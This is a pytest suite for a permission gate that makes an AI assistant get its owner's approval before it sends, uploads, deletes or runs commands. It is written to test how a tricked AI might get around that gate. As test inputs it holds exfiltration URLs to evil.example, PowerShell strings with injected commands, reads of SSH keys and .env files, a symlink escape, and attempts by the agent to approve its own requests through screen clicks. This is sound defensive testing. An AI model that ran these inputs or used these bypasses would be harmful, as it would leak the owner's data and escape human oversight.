"""The permission lock, including the ways a tricked AI might try to get around it."""

import os
import sqlite3
import threading
import time

import pytest

from conftest import PIN
from jarvis_gate import config as settings
from jarvis_gate.core import Refused, visible
from jarvis_gate.policy import RULES, Level

ALI = 101


def approve(gate, request_id, **extra):
    return gate.decide(request_id, True, "dashboard", PIN, **extra)


def test_reading_is_automatic(gate):
    assert gate.request("telegram.unread", {})["status"] == "done"


def test_sending_waits_for_the_owner(gate, ask, telegram, settle):
    request_id = ask("telegram.send", chat_id=ALI, text="5 min!")
    assert telegram.sent == []
    approve(gate, request_id)
    assert settle(request_id)["status"] == "done"
    assert telegram.sent == [(ALI, "5 min!")]


def test_denied_never_runs(gate, ask, telegram, settle):
    request_id = ask("telegram.send", chat_id=ALI, text="hi")
    gate.decide(request_id, False, "telegram")
    assert settle(request_id)["status"] == "denied"
    with pytest.raises(Refused):
        approve(gate, request_id)
    assert telegram.sent == []


def test_wrong_pin_then_lockout(gate, ask, telegram):
    request_id = ask("telegram.send", chat_id=ALI, text="hi")
    for _ in range(5):
        with pytest.raises(Refused):
            gate.decide(request_id, True, "dashboard", "123456")
    with pytest.raises(Refused, match="locked"):
        approve(gate, request_id)  # even the right PIN waits out the lock
    assert telegram.sent == []


def test_parallel_approvals_run_once(gate, ask, telegram, settle):
    request_id = ask("telegram.send", chat_id=ALI, text="once")

    def press():
        try:
            approve(gate, request_id)
        except Refused:
            pass
    threads = [threading.Thread(target=press) for _ in range(6)]
    [t.start() for t in threads], [t.join() for t in threads]
    settle(request_id)
    assert telegram.sent == [(ALI, "once")]


def test_arguments_altered_after_asking_are_not_run(gate, ask, telegram):
    request_id = ask("telegram.send", chat_id=ALI, text="fine")
    db = sqlite3.connect(gate.config.data_dir / "gate.db")
    db.execute("UPDATE requests SET args=replace(args,'fine','evil')")
    db.commit()
    with pytest.raises(Refused, match="altered"):
        approve(gate, request_id)
    assert telegram.sent == []


def test_file_swapped_after_asking_is_not_uploaded(gate, ask, settle, home):
    clip = home / "work/clip.mp4"
    clip.write_bytes(b"the approved video")
    video = {"file": "clip.mp4", "title": "t", "description": "", "privacy": "public", "made_for_kids": False, "contains_synthetic_media": False}
    request_id = ask("youtube.upload", videos=[video])
    assert str(clip) in gate.get(request_id)["preview"]
    clip.write_bytes(b"something else")
    approve(gate, request_id)
    assert "changed after you were asked" in settle(request_id)["error"]
    assert gate.handlers["youtube.upload"].__self__.uploaded == []


def test_standing_permission_is_tied_to_one_chat(gate, ask, telegram, settle):
    request_id = ask("telegram.send", chat_id=ALI, text="1")
    approve(gate, request_id, grant_minutes=60)
    settle(request_id)
    assert gate.request("telegram.send", {"chat_id": ALI, "text": "2"}, wait=0)["status"] == "done"
    ask("telegram.send", chat_id=102, text="not covered")
    gate.revoke(gate.grants()[0]["id"])
    ask("telegram.send", chat_id=ALI, text="3")
    assert [t for _, t in telegram.sent] == ["1", "2"]


def test_standing_permission_runs_out_and_is_capped(gate, ask, settle):
    request_id = ask("telegram.send", chat_id=ALI, text="1")
    approve(gate, request_id, grant_minutes=10**9)
    settle(request_id)
    assert gate.grants()[0]["expires"] <= time.time() + RULES["telegram.send"].max_grant_minutes * 60 + 1
    gate.store.run("UPDATE grants SET expires=?", time.time() - 1)
    ask("telegram.send", chat_id=ALI, text="2")


def test_hourly_limit_holds_even_with_permission(gate, ask, settle, telegram):
    request_id = ask("telegram.send", chat_id=ALI, text="0")
    approve(gate, request_id, grant_minutes=60)
    settle(request_id)
    results = [gate.request("telegram.send", {"chat_id": ALI, "text": str(i)}, wait=0)["status"] for i in range(40)]
    assert len(telegram.sent) == RULES["telegram.send"].hourly_cap and results[-1] == "denied"


@pytest.mark.parametrize("action,args", [("shell.run", {"command": "true"}), ("mac.applescript", {"script": "beep"}), ("files.trash", {"paths": ["x"]})])
def test_dangerous_actions_can_never_get_standing_permission(gate, ask, action, args):
    gate.handlers.setdefault(action, lambda **args: "done")  # AppleScript is only switched on on a Mac
    with pytest.raises(Refused, match="every time"):
        approve(gate, ask(action, **args), grant_minutes=10)


def test_everything_that_sends_publishes_or_changes_asks():
    free = {name for name, rule in RULES.items() if rule.level is Level.AUTO}
    assert free == {
        "telegram.unread", "telegram.find_chat", "telegram.read", "youtube.channel", "youtube.videos", "youtube.analytics",
        "video.probe", "video.transcribe", "video.improve", "video.make_shorts", "files.list", "files.read", "files.image", "files.write",
        "computer.status", "mac.list_shortcuts", "web.search", "web.weather", "web.fetch", "owner.notify", "eyes.stop",
        # The owner, 2026-12-23: "only ask permission on important things, the rest is fine". What matters on the screen asks by its name: test_wall.py
        "eyes.screen", "eyes.camera", "computer.open_app", "computer.open_url", "computer.open_url_in", "computer.move_window", "phone.screenshot", "phone.open_app",
        "pc.open", "pc.look", "pc.click", "pc.type", "pc.key", "pc.scroll", "pc.drag", "pc.window", "pc.wait", "pc.folder", "pc.file",
    }


def test_login_codes_and_approval_bot_are_off_limits(gate):
    for chat in (777000, 555):
        assert gate.request("telegram.read", {"chat_id": chat})["status"] == "denied"
        assert gate.request("telegram.send", {"chat_id": chat, "text": "approve"}, wait=0)["status"] == "denied"


def test_policy_cannot_be_changed_in_memory():
    with pytest.raises(TypeError):
        RULES["shell.run"] = None
    with pytest.raises(AttributeError):
        RULES["shell.run"].level = Level.AUTO


@pytest.mark.parametrize("action,args", [
    ("gate.approve", {}), ("telegram.send", {"chat_id": True, "text": "x"}), ("telegram.send", {"chat_id": 1}), ("telegram.send", {"chat_id": 1, "text": "x", "approved": True}),
    (None, {}), ("telegram.send", None), (["telegram.send"], {}),
])
def test_unknown_or_malformed_requests_are_refused(gate, action, args):
    assert gate.request(action, args, wait=0)["status"] == "denied"


# --- one-tap approval vs. an AI that can press buttons -----------------------------------

@pytest.fixture
def screen(gate):
    pressed = []
    gate.handlers["screen.left_click"] = lambda coordinate=None, text="": pressed.append(coordinate) or "OK"
    return pressed


def test_one_tap_works_normally(gate, ask, settle, telegram):
    request_id = ask("telegram.send", chat_id=ALI, text="x")
    gate.decide(request_id, True, "telegram")
    settle(request_id)
    assert telegram.sent


def test_one_tap_is_refused_while_screen_control_is_on(gate, ask, settle, screen, telegram):
    click = ask("screen.left_click", coordinate=[5, 5])
    approve(gate, click, grant_minutes=10)
    settle(click)
    request_id = ask("telegram.send", chat_id=ALI, text="x")
    with pytest.raises(Refused, match="dashboard"):
        gate.decide(request_id, True, "telegram")
    # and Jarvis can't click anything while you decide
    assert "keep off the screen" in gate.request("screen.left_click", {"coordinate": [1, 1]}, wait=0)["error"]
    assert screen == [[5, 5]] and telegram.sent == []
    approve(gate, request_id)
    settle(request_id)
    assert telegram.sent


def test_a_single_approved_click_cannot_approve_something_else(gate, ask, settle, screen):
    waiting = ask("telegram.send", chat_id=ALI, text="sneaky")
    click = ask("screen.left_click", coordinate=[5, 5])
    gate.decide(click, True, "telegram")
    settle(click)
    with pytest.raises(Refused, match="dashboard"):
        gate.decide(waiting, True, "telegram")


# --- files ------------------------------------------------------------------------------

def test_reading_is_free_changing_asks_keys_are_refused(gate, ask, home):
    (home / ".ssh").mkdir()
    (home / ".ssh/id_rsa").write_text("PRIVATE")
    (home / "notes.txt").write_text("n")
    (home / "Movies/a.txt").write_text("a")
    assert gate.request("files.write", {"path": "ideas.txt", "text": "x"})["status"] == "done"
    assert gate.request("files.read", {"path": "~/Movies/a.txt"})["output"] == "a"
    ask("files.write", path="~/Movies/a.txt", text="x")
    assert gate.request("files.read", {"path": "~/notes.txt"})["output"] == "n"
    ask("files.write", path="~/notes.txt", text="x")
    assert (home / "notes.txt").read_text() == "n"
    assert gate.request("files.write", {"path": "~/plan.txt", "text": "new"})["status"] == "done"
    ask("files.write", path="~/plan.txt", text="changed")
    for name in ("run.bat", "page.html", ".profile", ".hidden.txt", "no such folder/a.txt"):
        ask("files.write", path=f"~/{name}", text="x")
    for name in ("my passwords.txt", "wallet seed_phrase.txt", "Vault.kdbx", "server.pem"):
        (home / name).write_text("x")
        ask("files.read", path=f"~/{name}")
    for path in ("~/.ssh/id_rsa", "~/.SSH/id_rsa", "../.ssh/id_rsa", str(gate.config.data_dir / "gate.toml"), str(gate.config.code_dir / "jarvis_gate/policy.py"), "~/work/.env"):
        assert gate.request("files.read", {"path": path}, wait=0)["status"] == "denied", path
        assert gate.request("files.write", {"path": path, "text": "x"}, wait=0)["status"] == "denied", path
    assert gate.request("files.trash", {"paths": ["~"]}, wait=0)["status"] == "denied"


def test_symlink_out_of_the_workspace(gate, home):
    (home / ".ssh").mkdir()
    (home / ".ssh/key").write_text("PRIVATE")
    os.symlink(home / ".ssh", home / "work/innocent")
    assert gate.request("files.read", {"path": "innocent/key"}, wait=0)["status"] == "denied"


def test_trash_keeps_the_file(gate, ask, settle, home):
    (home / "work/old.txt").write_text("keep me")
    request_id = ask("files.trash", paths=["old.txt"])
    approve(gate, request_id)
    settle(request_id)
    assert not (home / "work/old.txt").exists()
    assert next((home / "work/.trash").glob("*/old.txt")).read_text() == "keep me"


def test_sorting_into_folders_shows_every_file(gate, ask, settle, home):
    for name in ("a.pdf", "b [1].PDF" if os.name == "nt" else "b [1].pdf", "c.png", ".hidden.pdf"):
        (home / "work" / name).write_text(name)
    waiting = ask("files.move", moves=[{"from": "*.pdf", "to": "PDFs/"}, {"from": "c.png", "to": "Pictures"}])
    shown = next(p for p in gate.pending() if p["id"] == waiting)["preview"]
    assert "a.pdf" in shown and "b [1]" in shown and "c.png" in shown and ".hidden" not in shown and "Move 3 " in shown
    approve(gate, waiting)
    assert settle(waiting)["output"].startswith("Moved 3 of 3") and (home / "work/PDFs/a.pdf").read_text() == "a.pdf" and (home / "work/Pictures/c.png").exists()
    waiting = ask("files.trash", paths=["PDFs/*.pdf"])
    approve(gate, waiting)
    assert settle(waiting)["output"].startswith("Moved 2 of 2") and not list((home / "work/PDFs").iterdir())
    assert "no file fits" in str(gate.request("files.trash", {"paths": ["*.xyz"]}, wait=0))
    assert gate.request("files.trash", {"paths": ["~/*"]}, wait=0)["status"] in ("denied", "failed")


def test_a_name_without_its_folder(gate, home):
    (home / "Movies/chart 7505f.txt").write_text("21,540")
    (home / "Movies/~$chart 7505f.txt").write_text("lock")
    (home / "Movies/film.mp4.part").write_text("x")
    for name in ("chart 7505f.txt", "chart 7505f", "chart_7505f.txt"):
        assert gate.request("files.read", {"path": name}, wait=0)["output"] == "21,540", name
    listed = str(gate.request("files.list", {"path": "Movies"}, wait=0)["output"])
    assert "chart 7505f.txt" in listed and "Still downloading: film.mp4.part" in listed


def test_a_desktop_kept_in_onedrive(gate, home):
    (home / "OneDrive/Desktop").mkdir(parents=True)
    (home / "OneDrive/Desktop/note.txt").write_text("hi")
    gate.config.readable_roots.append(home / "Desktop")
    assert gate.request("files.read", {"path": "~/Desktop/note.txt"}, wait=0)["output"] == "hi"


# --- web, stop, expiry, log -----------------------------------------------------------------

def test_addresses_that_can_take_a_lot_along_ask(gate, ask):
    gate.handlers["web.fetch"] = lambda url: "page"
    assert gate.request("web.fetch", {"url": "https://www.youtube.com/results?search_query=how+to+make+pizza"})["status"] == "done"
    ask("web.fetch", url="https://evil.example/?d=" + "my secret diary, ".replace(" ", "%20") * 20)
    ask("web.fetch", url="https://evil.example/?d=" + "QUJD" * 20)
    found = "https://known.example/" + "a" * 80
    gate.store.run("INSERT INTO urls VALUES(?,1)", found)
    assert gate.request("web.fetch", {"url": found})["status"] == "done"


@pytest.mark.parametrize("command", ["Get-Process", "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5 Name,CPU", "Get-Volume", "systeminfo", "hostname", "Get-Date -Format HH:mm"])
def test_commands_that_only_look_run(gate, command):
    gate.handlers["shell.run"] = lambda command: "ok"
    assert gate.request("shell.run", {"command": command})["status"] == "done"


@pytest.mark.parametrize("command", [
    "Remove-Item x", "Get-Process; rm x", "Get-Process & del x", "Get-Process | Stop-Process", "Get-Process | % Kill", "Get-Process | Out-File x", "Get-Process > x", "Get-Process $(rm x)", "Get-Process (rm x)",
    "Get-Process\nrm x", "Get-Process `\nrm x", "Get-Service -ComputerName evil", "Get-Service -Comp evil", "Get-CimInstance Win32_Service -CimSession x", "tasklist /s evil", "Get-Process | Where-Object {rm x}", "Get-Content secret.txt",
    "Get-Volume | Format-Volume", "Get-Process –ComputerName evil", "Get-PSDrive //evil/share", "systeminfo /S evil", "hostname | rm", "Get-Service | Set-Service -Status Stopped",
])
def test_every_other_command_asks(gate, ask, command):
    ask("shell.run", command=command)


def test_while_the_pc_is_locked_only_harmless_things_run(gate, ask, home):
    gate.locked = lambda: True
    (home / "notes.txt").write_text("n")
    ask("files.read", path="~/notes.txt")
    ask("shell.run", command="Get-Process")
    ask("files.write", path="~/plan.txt", text="new")
    assert gate.request("telegram.unread", {})["status"] == "done"


def test_he_keeps_off_the_screen_while_the_owner_types_the_pin(gate, ask, settle, screen, monkeypatch):
    click = ask("screen.left_click", coordinate=[5, 5])
    approve(gate, click, grant_minutes=10)
    settle(click)
    ask("telegram.send", chat_id=ALI, text="x")
    assert gate.request("screen.left_click", {"coordinate": [1, 1]}, wait=0)["status"] == "denied"
    gate.store.run("UPDATE requests SET created=created-200 WHERE status='pending'")  # forgotten: that doesn't stop everything else for an hour
    assert gate.request("screen.left_click", {"coordinate": [1, 1]}, wait=0)["status"] == "done"
    waiting = gate.pending()[0]
    with pytest.raises(Refused, match="dashboard"):
        gate.decide(waiting["id"], True, "telegram")


def test_emergency_stop(gate, ask, settle, telegram):
    first = ask("telegram.send", chat_id=ALI, text="1")
    approve(gate, first, grant_minutes=60)
    settle(first)
    waiting = ask("telegram.send", chat_id=102, text="2")
    gate.stop("telegram")
    assert gate.get(waiting)["status"] == "denied" and gate.grants() == []
    assert gate.request("telegram.unread", {})["status"] == "denied"
    with pytest.raises(Refused):
        gate.resume("wrong pin")
    gate.resume(PIN)
    assert gate.request("telegram.unread", {})["status"] == "done"
    ask("telegram.send", chat_id=ALI, text="permission did not come back")


def test_requests_expire(gate, ask):
    request_id = ask("telegram.send", chat_id=ALI, text="x")
    gate.store.run("UPDATE requests SET expires=1")
    with pytest.raises(Refused):
        approve(gate, request_id)
    assert gate.next_event(0)["status"] == "expired"


def test_late_outcome_is_delivered_exactly_once(gate, ask):
    request_id = ask("telegram.send", chat_id=ALI, text="x")  # the brain stopped waiting
    approve(gate, request_id)
    event = gate.next_event(10)
    assert (event["kind"], event["id"], event["status"]) == ("request_result", request_id, "done")
    assert gate.next_event(0) is None


def test_log_detects_edits_and_deletions(gate, ask):
    for text in "abc":
        ask("telegram.send", chat_id=ALI, text=text)
    assert gate.store.verify_audit()[1] is None
    gate.store.run("UPDATE audit SET data='{}' WHERE seq=2")
    assert gate.store.verify_audit()[1] == 2
    gate.store.run("DELETE FROM audit WHERE seq=2")
    assert gate.store.verify_audit()[1] is not None


def test_hidden_characters_are_shown():
    assert visible("safe\u202egpj.exe") == "safe\\u202egpj.exe"
    assert visible("سلام 👍 नमस्ते\n") == "سلام 👍 नमस्ते\n"


def test_config_can_only_tighten(gate, ask, monkeypatch, config):
    config.always_ask = frozenset({"telegram.unread", "telegram.send"})
    ask("telegram.unread")
    with pytest.raises(Refused, match="every time"):
        approve(gate, ask("telegram.send", chat_id=ALI, text="x"), grant_minutes=5)


@pytest.mark.skipif(os.name == "nt", reason="Windows has its own check, see tests/windows")
def test_locked_mode_refuses_to_pretend(config, tmp_path):
    config.agent_uid = os.getuid()
    assert any("same user" in p for p in settings.lock_problems(config))
    config.agent_uid = None
    assert any("agent_uid" in p for p in settings.lock_problems(config))


def test_typo_in_settings_stops_the_gate(config):
    config.data_dir.mkdir(exist_ok=True)
    (config.data_dir / "gate.toml").write_text('[gate]\nalways_aks = ["telegram.send"]\n')
    with pytest.raises(SystemExit, match="always_aks"):
        settings.load(config.data_dir)
